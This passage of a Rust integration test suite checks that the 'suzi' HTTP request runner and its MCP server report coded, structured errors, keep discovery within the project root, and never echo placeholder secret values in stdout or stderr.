        "[secrets]\nzeta = \"secret-zeta-value-4d2\"\nalpha = \"secret-alpha-value-7c9\"\n",
    );
    dir.write(
        ".suzi/sessions/s2/session.json",
        r#"{"cookie":"session-secret-value-two-88b"}"#,
    );
    dir.write(
        ".suzi/sessions/s1/session.json",
        r#"{"cookie":"session-secret-value-one-99a"}"#,
    );
    let input = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "list_environments", "arguments": {}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "list_secrets", "arguments": {}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "list_sessions", "arguments": {}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "list_environments"}}),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let expected = [
        (2_i64, serde_json::json!({"environments": ["dev", "qa"]})),
        (3, serde_json::json!({"secrets": ["alpha", "zeta"]})),
        (4, serde_json::json!({"sessions": ["s1", "s2"]})),
        (5, serde_json::json!({"environments": ["dev", "qa"]})),
    ];
    for (id, payload) in &expected {
        let call = &responses[id]["result"];
        assert_eq!(call["isError"], false, "id {id}: {call}");
        let parsed: Value =
            serde_json::from_str(call["content"][0]["text"].as_str().unwrap()).unwrap();
        assert_eq!(&parsed, payload, "id {id}");
        assert_eq!(&call["structuredContent"], payload, "id {id}");
    }
    for leak in [
        "mcp-env-only.example",
        "mcp-dev-only.example",
        "secret-zeta-value-4d2",
        "secret-alpha-value-7c9",
        "session-secret-value-two-88b",
        "session-secret-value-one-99a",
    ] {
        assert!(!stdout_text.contains(leak), "stdout leaked {leak}");
        assert!(!stderr_text.contains(leak), "stderr leaked {leak}");
    }
    assert!(
        !dir.path().join(".suzi/.gitignore").exists(),
        "read-only MCP discovery must not mutate .suzi/.gitignore"
    );

    let bad = TestDir::new("mcp-discovery-malformed");
    bad.write("suzi.toml", "[defaults]\nunknown_key = 1\n");
    let input = format!(
        "{}\n{}\n{}\n",
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "integration-test", "version": "0.1.0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "list_environments", "arguments": {}}}),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(&bad, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    let call = &responses[&2]["result"];
    assert_eq!(call["isError"], true, "{call}");
    let envelope = &call["structuredContent"]["error"];
    assert_eq!(envelope["code"], "config", "{call}");
    assert_eq!(envelope["context"]["tool"], "list_environments");
    assert_eq!(envelope["context"]["line"], 2, "{call}");
    assert!(
        envelope["context"]["file"]
            .as_str()
            .unwrap()
            .ends_with("suzi.toml"),
        "{call}"
    );
    let text = call["content"][0]["text"].as_str().unwrap();
    assert!(text.contains("failed to parse config"), "{text}");
    assert!(text.contains("unknown field"), "{text}");
}

#[test]
fn discovery_malformed_config_errors_do_not_leak_values() {
    let dir = TestDir::new("discovery-redact-errors");
    let secret = "super-secret-config-value-110";
    dir.write(
        "bad-type.toml",
        &format!("[defaults]\ntimeout_secs = \"{secret}\"\n"),
    );
    for args in [
        &["config", "show", "--json", "--config", "bad-type.toml"][..],
        &["env", "list", "--config", "bad-type.toml"][..],
    ] {
        let out = suzi(dir.path(), args);
        assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
        assert!(stdout(&out).is_empty(), "stdout: {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains("failed to parse config"), "{err}");
        assert!(err.contains("bad-type.toml"), "{err}");
        assert!(err.contains("invalid TOML"), "{err}");
        assert!(err.contains("line 2"), "{err}");
        assert_no_leaks(&out, &[secret], "bad-type config");
    }

    let unterminated = "unterminated-secret-110";
    dir.write(
        "unterminated.toml",
        &format!("[defaults]\nbase_url = \"{unterminated}\n"),
    );
    let out = suzi(
        dir.path(),
        &["env", "list", "--json", "--config", "unterminated.toml"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert_no_leaks(&out, &[unterminated], "unterminated config");
    assert!(stderr(&out).contains("invalid TOML"), "{}", stderr(&out));

    dir.write("unknown.toml", "[defaults]\nunknown_setting = true\n");
    let out = suzi(
        dir.path(),
        &["config", "show", "--json", "--config", "unknown.toml"],
    );
    assert_eq!(out.status.code(), Some(2));
    let err = stderr(&out);
    assert!(err.contains("failed to parse config"), "{err}");
    assert!(err.contains("unknown field"), "{err}");
    assert!(err.contains("unknown_setting"), "{err}");

    let backend_secret = "secret-backend-value-110";
    let session_secret = "secret session value 110";
    for (file, marker, content, expected) in [
        (
            "bad-backend.toml",
            backend_secret,
            format!("[secrets]\nbackend = \"{backend_secret}\"\n"),
            "must be \"file\", \"keyring\", or \"command\"",
        ),
        (
            "bad-session.toml",
            session_secret,
            format!("[defaults]\nsession = \"{session_secret}\"\n"),
            "invalid session name",
        ),
    ] {
        dir.write(file, &content);
        for args in [
            vec!["config", "show", "--json", "--config", file],
            vec!["env", "list", "--config", file],
        ] {
            let out = suzi(dir.path(), &args);
            assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
            assert!(stdout(&out).is_empty(), "stdout: {}", stdout(&out));
            let err = stderr(&out);
            assert!(err.contains(expected), "{err}");
            assert_no_leaks(&out, &[marker], "semantic config");
        }
    }

    for (idx, (marker, content, expected)) in [
        (
            secret,
            format!("[defaults]\ntimeout_secs = \"{secret}\"\n"),
            "invalid TOML",
        ),
        (
            backend_secret,
            format!("[secrets]\nbackend = \"{backend_secret}\"\n"),
            "must be \"file\", \"keyring\", or \"command\"",
        ),
        (
            session_secret,
            format!("[defaults]\nsession = \"{session_secret}\"\n"),
            "invalid session name",
        ),
    ]
    .into_iter()
    .enumerate()
    {
        let bad = TestDir::new(&format!("discovery-redact-mcp-{idx}"));
        bad.write("suzi.toml", &content);
        let input = format!(
            "{}\n{}\n{}\n",
            serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "integration-test", "version": "0.1.0"}}}),
            serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
            serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "list_environments", "arguments": {}}}),
        );
        let (status, stdout_text, stderr_text) = run_mcp_session(&bad, &[], &input);
        assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
        assert!(
            !stdout_text.contains(marker),
            "stdout leaked secret: {stdout_text}"
        );
        assert!(
            !stderr_text.contains(marker),
            "stderr leaked secret: {stderr_text}"
        );
        let responses = parse_mcp_responses(&stdout_text, &stderr_text);
        let call = &responses[&2]["result"];
        assert_eq!(call["isError"], true, "{call}");
        let envelope = &call["structuredContent"]["error"];
        assert_eq!(envelope["code"], "config", "{call}");
        assert_eq!(content_text(call), call["structuredContent"]);
        let message = envelope["message"].as_str().unwrap();
        assert!(message.contains(expected), "{message}");
    }
}

#[test]
fn mcp_discover_config_does_not_read_parent_of_server_root() {
    let dir = TestDir::new("mcp-discovery-confined");
    dir.write(
        "repo/suzi.toml",
        r#"[environments.dev]
base_url = "http://mcp-parent-outside.invalid"
"#,
    );
    dir.write("repo/service/request.http", "GET {{base_url}}/ping\n");
    let service = dir.path().join("repo/service");
    let input = format!(
        "{}\n{}\n{}\n{}\n",
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "integration-test", "version": "0.1.0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "request.http", "dry_run": true, "env": "dev", "discover_config": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "list_environments", "arguments": {}}}),
    );
    let mut cmd = suzi_bin();
    cmd.current_dir(&service)
        .args(["mcp"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(input.as_bytes())
        .unwrap();
    let output = child.wait_with_output().unwrap();
    let stdout_text = String::from_utf8_lossy(&output.stdout).to_string();
    let stderr_text = String::from_utf8_lossy(&output.stderr).to_string();
    assert_eq!(output.status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    let run_call = &responses[&2]["result"];
    assert_eq!(run_call["isError"], true, "{run_call}");
    let envelope = &run_call["structuredContent"]["error"];
    assert_eq!(envelope["code"], "config", "{run_call}");
    assert_eq!(envelope["context"]["tool"], "run_requests");
    assert_eq!(envelope["context"]["environment"], "dev");
    assert!(
        envelope["context"]["file"]
            .as_str()
            .unwrap()
            .ends_with("suzi.toml"),
        "{run_call}"
    );
    let text = run_call["content"][0]["text"].as_str().unwrap();
    assert!(text.contains("unknown environment `dev`"), "{text}");
    let env_call = &responses[&3]["result"];
    assert_eq!(env_call["isError"], false, "{env_call}");
    let env_doc: Value =
        serde_json::from_str(env_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(env_doc, serde_json::json!({"environments": []}));
    assert!(!stdout_text.contains("mcp-parent-outside.invalid"));
    assert!(!stderr_text.contains("mcp-parent-outside.invalid"));
}

#[test]
fn structured_errors_cli_envelope_context_redaction_and_compatibility() {
    let dir = TestDir::new("structured-errors-cli");
    let server = TestServer::start();

    dir.write("good.http", &format!("GET {}/status/200\n", server.base()));
    dir.write("bad.http", "GET\n");

    // Default human parse errors are unchanged; the opt-in envelope adds structure.
    let out = suzi(dir.path(), &["run", "bad.http"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    assert!(
        stderr(&out).starts_with("error: bad.http:1:"),
        "{}",
        stderr(&out)
    );
    assert!(!stderr(&out).trim_start().starts_with('{'));

    let out = suzi(dir.path(), &["run", ".", "--error-json"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    assert_eq!(server.request_count(), 0);
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1, "{envelopes:?}");
    assert_eq!(envelopes[0]["error"]["code"], "parse");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "run");
    assert!(
        envelopes[0]["error"]["context"]["file"]
            .as_str()
            .unwrap()
            .ends_with("bad.http")
    );
    assert_eq!(envelopes[0]["error"]["context"]["line"], 1);

    for (args, expected_file) in [
        (
            vec![
                "run",
                "good.http",
                "--dry-run",
                "--cacert",
                "missing-ca.pem",
                "--error-json",
            ],
            "missing-ca.pem",
        ),
        (
            vec![
                "run",
                "good.http",
                "--dry-run",
                "--client-cert",
                "missing-client.pem",
                "--client-key",
                "missing-key.pem",
                "--error-json",
            ],
            "missing-client.pem",
        ),
        (
            vec![
                "run",
                "good.http",
                "--dry-run",
                "--client-cert",
                "good.http",
                "--client-key",
                "missing-key.pem",
                "--error-json",
            ],
            "missing-key.pem",
        ),
    ] {
        let out = suzi(dir.path(), &args);
        assert_eq!(
            out.status.code(),
            Some(2),
            "args {args:?}: {}",
            stderr(&out)
        );
        assert_eq!(stdout(&out), "");
        let envelopes = error_envelopes(&out);
        assert_eq!(envelopes.len(), 1, "args {args:?}: {}", stderr(&out));
        assert_eq!(envelopes[0]["error"]["code"], "config");
        assert_eq!(envelopes[0]["error"]["context"]["command"], "run");
        assert_eq!(envelopes[0]["error"]["context"]["file"], expected_file);
        assert_eq!(server.request_count(), 0);
    }

    // Malformed config: stable code and file/line/column without echoing values.
    let config_marker = "config-secret-marker-111";
    dir.write(
        "bad.toml",
        &format!("[defaults]\ntimeout_secs = \"{config_marker}\"\n"),
    );
    let out = suzi(
        dir.path(),
        &["run", "good.http", "--config", "bad.toml", "--error-json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1);
    assert_eq!(envelopes[0]["error"]["code"], "config");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "run");
    assert_eq!(envelopes[0]["error"]["context"]["file"], "bad.toml");
    assert_eq!(envelopes[0]["error"]["context"]["line"], 2);
    assert!(
        envelopes[0]["error"]["context"]["column"]
            .as_u64()
            .is_some()
    );
    assert!(!stderr(&out).contains(config_marker));
    assert!(!stdout(&out).contains(config_marker));
    assert_eq!(server.request_count(), 0);

    let out = suzi(dir.path(), &["run", "good.http", "--config", "bad.toml"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    assert!(
        stderr(&out).starts_with("error: failed to parse config `bad.toml` at line 2, column "),
        "{}",
        stderr(&out)
    );
    assert!(!stderr(&out).contains(config_marker));

    let out = suzi(
        dir.path(),
        &["config", "show", "--config", "bad.toml", "--error-json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "config");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "config show");
    assert_eq!(envelopes[0]["error"]["context"]["file"], "bad.toml");
    assert_eq!(envelopes[0]["error"]["context"]["line"], 2);
    assert!(!stderr(&out).contains(config_marker));

    // Clap usage errors: before and after subcommands, unknown flags, missing args.
    for args in [
        &["--error-json", "run", "--timeout", "0"][..],
        &["run", "--timeout", "0", "--error-json"][..],
        &["run", "--json", "--timeout", "0", "--error-json"][..],
    ] {
        let out = suzi(dir.path(), args);
        assert_eq!(out.status.code(), Some(2), "{args:?}");
        assert_eq!(stdout(&out), "");
        let envelopes = error_envelopes(&out);
        assert_eq!(envelopes.len(), 1, "{envelopes:?}");
        assert_eq!(envelopes[0]["error"]["code"], "usage");
        assert_eq!(envelopes[0]["error"]["context"]["command"], "run");
        assert_eq!(envelopes[0]["error"]["context"]["argument"], "--timeout");
        assert!(
            envelopes[0]["error"]["message"]
                .as_str()
                .unwrap()
                .contains("timeout must be greater than 0 seconds"),
            "{}",
            envelopes[0]
        );
    }
    let out = suzi(dir.path(), &["--json-errors", "--bogus"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1);
    assert_eq!(envelopes[0]["error"]["code"], "usage");
    assert_eq!(envelopes[0]["error"]["context"]["argument"], "--bogus");
    assert!(envelopes[0]["error"]["context"].get("command").is_none());

    let out = suzi(dir.path(), &["--error-json", "secret", "set"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "usage");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "secret set");

    let out = suzi(dir.path(), &["run", "--timeout", "0"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("timeout must be greater than 0 seconds"),
        "{}",
        stderr(&out)
    );
    assert!(!stderr(&out).trim_start().starts_with('{'));

    let out = suzi(dir.path(), &["--error-json", "--help"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(stdout(&out).contains("Usage:"), "{}", stdout(&out));
    assert_eq!(stderr(&out), "");

    // No-match errors are stable; list still succeeds with no matches.
    fs::create_dir_all(dir.path().join("empty")).unwrap();
    let out = suzi(dir.path(), &["run", "empty", "--error-json"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "no_match");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "run");

    let out = suzi(
        dir.path(),
        &["run", "good.http", "--tag", "nope", "--error-json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "no_match");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "run");

    let out = suzi(
        dir.path(),
        &["list", "good.http", "--tag", "nope", "--error-json"],
    );
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "");
    assert_eq!(stderr(&out), "");
    assert_eq!(server.request_count(), 0);

    // Missing variables fail per request (exit 1) with context and redaction.
    let secret_marker = "resolved-secret-marker-111";
    dir.write(
        "missing.http",
        &format!(
            "# @name missing\nGET {}/status/200?t={{{{secret:present}}}}&u={{{{missing_var_xyz}}}}\n",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "missing.http", "--error-json"],
        &[("SUZI_SECRET_PRESENT", secret_marker)],
    );
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stdout(&out).starts_with("FAIL  missing  "),
        "{}",
        stdout(&out)
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1);
    assert_eq!(envelopes[0]["error"]["code"], "missing_var");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "run");
    assert_eq!(envelopes[0]["error"]["context"]["request"], "missing");
    assert_eq!(envelopes[0]["error"]["context"]["file"], "missing.http");
    assert_eq!(
        envelopes[0]["error"]["context"]["variable"],
        "missing_var_xyz"
    );
    assert!(!stdout(&out).contains(secret_marker));
    assert!(!stderr(&out).contains(secret_marker));
    assert_eq!(server.request_count(), 0);

    dir.write(
        "missing-secret.http",
        &format!(
            "# @name nosecret\nGET {}/status/200?t={{{{secret:nope_secret_xyz}}}}\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "missing-secret.http", "--error-json"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stdout(&out).starts_with("FAIL  nosecret  "),
        "{}",
        stdout(&out)
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "missing_var");
    assert_eq!(envelopes[0]["error"]["context"]["request"], "nosecret");
    assert_eq!(
        envelopes[0]["error"]["context"]["variable"],
        "nope_secret_xyz"
    );
    assert_eq!(server.request_count(), 0);

    let out = suzi_with_env(
        dir.path(),
        &["run", "missing.http", "--json", "--error-json"],
        &[("SUZI_SECRET_PRESENT", secret_marker)],
    );
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    assert_eq!(doc["summary"]["failed"], 1);
    assert!(
        doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("missing variable `missing_var_xyz`")
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1);
    assert_eq!(envelopes[0]["error"]["code"], "missing_var");
    assert!(!stdout(&out).contains(secret_marker));
    assert!(!stderr(&out).contains(secret_marker));

    // Transport failures and assertion failures get coded envelopes too.
    let closed_addr = {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.local_addr().unwrap()
    };
    let transport_marker = "transport-secret-marker-222";
    dir.write(
        "transport.http",
        &format!("# @name boom\nGET http://{closed_addr}/x?token={{{{secret:transport_tok}}}}\n"),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "transport.http", "--error-json"],
        &[("SUZI_SECRET_TRANSPORT_TOK", transport_marker)],
    );
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stdout(&out).starts_with("FAIL  boom  request failed:"),
        "{}",
        stdout(&out)
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1);
    assert_eq!(envelopes[0]["error"]["code"], "transport");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "run");
    assert_eq!(envelopes[0]["error"]["context"]["request"], "boom");
    assert_eq!(envelopes[0]["error"]["context"]["file"], "transport.http");
    assert!(!stdout(&out).contains(transport_marker));
    assert!(!stderr(&out).contains(transport_marker));
    assert!(
        stdout(&out).contains("token=***"),
        "secret was not redacted: {}",
        stdout(&out)
    );

    dir.write(
        "assert.http",
        &format!(
            "# @name acheck\n# @assert status == 201\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "assert.http", "--error-json"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stdout(&out).starts_with("FAIL  acheck  200"),
        "{}",
        stdout(&out)
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "assertion");
    assert_eq!(envelopes[0]["error"]["context"]["request"], "acheck");
    assert_eq!(server.request_count(), 1);

    // Successful output is byte-identical with and without --error-json.
    dir.write(
        "ok.http",
        &format!(
            "# @name ok\n# @assert status == 200\nGET {}/status/200\n",
            server.base()
        ),
    );
    let plain_json = suzi(dir.path(), &["run", "ok.http", "--json"]);
    let opt_json = suzi(dir.path(), &["run", "ok.http", "--json", "--error-json"]);
    assert_eq!(plain_json.status.code(), Some(0));
    assert_eq!(opt_json.status.code(), Some(0));
    let plain_value = json(&plain_json);
    let opt_value = json(&opt_json);
    let mut plain_compare = plain_value.clone();
    let mut opt_compare = opt_value.clone();
    for key in ["duration_ms", "timing"] {
        plain_compare["results"][0][key] = 0.into();
        opt_compare["results"][0][key] = 0.into();
    }
    assert_eq!(plain_compare, opt_compare);
    assert!(opt_value.get("error").is_none(), "{opt_value}");
    assert_eq!(stderr(&opt_json), "");
    let plain_human = suzi(dir.path(), &["run", "ok.http"]);
    let opt_human = suzi(dir.path(), &["run", "ok.http", "--error-json"]);
    assert_eq!(plain_human.status.code(), Some(0));
    assert_eq!(opt_human.status.code(), Some(0));
    let duration = Regex::new(r"\d+ms").unwrap();
    assert_eq!(
        duration.replace_all(&stdout(&plain_human), "Xms"),
        duration.replace_all(&stdout(&opt_human), "Xms")
    );
    assert_eq!(stderr(&opt_human), "");

    // Install and UI failures honor the flag as well.
    let out = suzi(dir.path(), &["install", "--error-json"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "usage");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "install");

    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let out = suzi(
        dir.path(),
        &["ui", "--port", &port.to_string(), "--error-json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "config");
    assert_eq!(envelopes[0]["error"]["context"]["command"], "ui");
    assert!(
        envelopes[0]["error"]["message"]
            .as_str()
            .unwrap()
            .contains("failed to bind 127.0.0.1")
    );
    drop(listener);
}

#[test]
fn structured_errors_path_context_for_download_and_client_identity() {
    let dir = TestDir::new("structured-path-context");
    let server = TestServer::start();
    dir.write("good.http", &format!("GET {}/status/200\n", server.base()));

    for (args, expected_file) in [
        (
            vec![
                "run",
                "good.http",
                "--dry-run",
                "--client-cert",
                "only-cert.pem",
                "--error-json",
            ],
            "only-cert.pem",
        ),
        (
            vec![
                "run",
                "good.http",
                "--dry-run",
                "--client-key",
                "only-key.pem",
                "--error-json",
            ],
            "only-key.pem",
        ),
    ] {
        let out = suzi(dir.path(), &args);
        assert_eq!(
            out.status.code(),
            Some(2),
            "args {args:?}: {}",
            stderr(&out)
        );
        assert_eq!(stdout(&out), "");
        let envelopes = error_envelopes(&out);
        assert_eq!(envelopes.len(), 1, "args {args:?}: {}", stderr(&out));
        assert_eq!(envelopes[0]["error"]["code"], "usage");
        assert_eq!(envelopes[0]["error"]["context"]["file"], expected_file);
    }
    assert_eq!(server.request_count(), 0);

    dir.write("not-a-dir", "file, not directory");
    dir.write(
        "download.http",
        &format!(
            "# @name dl\n# @download not-a-dir/out.bin\nGET {}/download-binary\n",
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "download.http", "--json", "--error-json"],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert!(
        doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("failed to create directory for download `not-a-dir/out.bin`"),
        "{doc}"
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1, "{envelopes:?}");
    assert_eq!(envelopes[0]["error"]["code"], "io");
    assert_eq!(envelopes[0]["error"]["context"]["request"], "dl");
    assert_eq!(
        envelopes[0]["error"]["context"]["file"],
        "not-a-dir/out.bin"
    );
}

#[test]
fn mcp_structured_errors_parse_context_and_per_request_no_leak() {
    let dir = TestDir::new("structured-errors-mcp");
    dir.write("broken.http", "GET\n");
    let missing_marker = "mcp-resolved-secret-marker-333";
    let transport_marker = "mcp-transport-secret-marker-444";
    let glob_marker = "mcp-invalid-glob-marker-555-[";
    let no_match_marker = "mcp-no-match-marker-777-*";
    let body_limit_marker = "mcp-invalid-body-limit-marker-666";
    let schema_type_marker = "mcp-schema-type-marker-888";
    let schema_backtick_marker = "867530912345";
    let outside_config = "../outside-config-marker-999.toml";
    let outside_env = "../outside-env-marker-998.toml";
    let outside_ca = "../outside-ca-marker-997.pem";
    let session_marker = "mcp invalid session marker 111";
    let tag_selection_marker = "mcp-selection-tag-marker-222";
    let request_selection_marker = "mcp-selection-request-marker-333";
    dir.write(
        "missing.http",
        "# @name miss\nGET http://127.0.0.1:9/x?t={{secret:mcp_present}}&u={{mcp_missing}}\n",
    );
    let closed_addr = {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.local_addr().unwrap()
    };
    dir.write(
        "transport.http",
        &format!("# @name boom\nGET http://{closed_addr}/x?t={{{{secret:mcp_tok}}}}\n"),
    );
    let input = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": "broken.http"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "broken.http"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "missing.http", "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "transport.http"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": glob_marker}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": no_match_marker, "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "missing.http", "body_limit": body_limit_marker, "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 9, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"timeout": schema_type_marker}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 10, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"session": 867530912345_u64}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 11, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "missing.http", "dry_run": true, "config": outside_config}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 12, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "missing.http", "dry_run": true, "env_file": outside_env}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 13, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "missing.http", "dry_run": true, "cacert": outside_ca}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 14, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "missing.http", "dry_run": true, "session": session_marker}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 15, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "transport.http", "dry_run": true, "tags": [tag_selection_marker]}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 16, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "transport.http", "dry_run": true, "request": [request_selection_marker]}}}),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(
        &dir,
        &[
            ("SUZI_SECRET_MCP_PRESENT", missing_marker),
            ("SUZI_SECRET_MCP_TOK", transport_marker),
        ],
        &input,
    );
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    for (id, tool) in [(2, "list_requests"), (3, "run_requests")] {
        let call = &responses[&id]["result"];
        assert_eq!(call["isError"], true, "{call}");
        let envelope = &call["structuredContent"]["error"];
        assert_eq!(envelope["code"], "parse", "{call}");
        assert_eq!(envelope["context"]["tool"], tool);
